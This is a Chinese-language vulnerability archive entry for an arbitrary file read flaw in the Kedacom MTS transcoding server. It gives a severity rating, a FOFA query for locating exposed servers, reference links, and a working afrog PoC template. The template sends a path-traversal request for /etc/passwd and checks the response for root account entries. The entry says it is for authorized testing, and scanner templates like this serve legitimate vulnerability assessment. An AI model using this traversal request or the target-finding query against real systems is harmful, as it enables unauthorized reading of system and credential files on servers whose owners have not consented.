---
title: 'kedacom-mts-file-read: 科达 MTS转码服务器 任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 科达MTS转码服务器
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/kedacom-mts-file-read.yaml
biupoc_url: https://poc.biu.life/ti/1mVqHohx7HD8VnrSMUy52KA9J9SoGIs7nEHXqugF-JwL-Y5Tjp5W188xWV_0BGMj6gYRws7O8ZpsjGIBQInUCwHkxSF5kz3dimaLHi1ymFhaR3dokPRd0B4fGIh59wUPlqKr7g
references:
- https://www.saury.net/1980.html
- https://blog.csdn.net/weixin_46801402/article/details/127646694
- https://www.cnvd.org.cn/patchInfo/show/225895
- https://github.com/emadshanab/goby-poc/blob/main/KEDACOM_MTS_transcoding_server_Fileread_CNVD_2020_48650.json
- https://github.com/SleepingBag945/dddd/releases
- https://cn-sec.com/archives/1661625.html
- https://github.com/Threekiii/Awesome-POC
- https://www.ddosi.org/afrog/
---

# kedacom-mts-file-read: 科达 MTS转码服务器 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/1mVqHohx7HD8VnrSMUy52KA9J9SoGIs7nEHXqugF-JwL-Y5Tjp5W188xWV_0BGMj6gYRws7O8ZpsjGIBQInUCwHkxSF5kz3dimaLHi1ymFhaR3dokPRd0B4fGIh59wUPlqKr7g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：科达MTS转码服务器
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

KEDACOM MTS转码服务器存在任意文件读取漏洞，攻击这通过漏洞可以读取服务器任意信息fofa: app="MTS转码服务器"

## PoC

```yaml
id: kedacom-mts-file-read

info:
  name: 科达 MTS转码服务器 任意文件读取漏洞
  author: zan8in
  severity: high
  description: |-
    KEDACOM MTS转码服务器存在任意文件读取漏洞，攻击这通过漏洞可以读取服务器任意信息
    fofa: app="MTS转码服务器"
  tags: kedacom,mts,lfi
  created: 2024/02/29

rules:
  r0:
    request:
      method: GET
      path: /../../../../../../../../etc/passwd
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_kedacom-mts-file-read-科达-mts转码服务器-任意文件读取漏洞.yaml`](../../pocs/2025/2025_kedacom-mts-file-read-科达-mts转码服务器-任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/kedacom-mts-file-read.yaml
- https://www.saury.net/1980.html
- https://blog.csdn.net/weixin_46801402/article/details/127646694
- https://www.cnvd.org.cn/patchInfo/show/225895
- https://github.com/emadshanab/goby-poc/blob/main/KEDACOM_MTS_transcoding_server_Fileread_CNVD_2020_48650.json
- https://github.com/SleepingBag945/dddd/releases
- https://cn-sec.com/archives/1661625.html
- https://github.com/Threekiii/Awesome-POC
- https://www.ddosi.org/afrog/
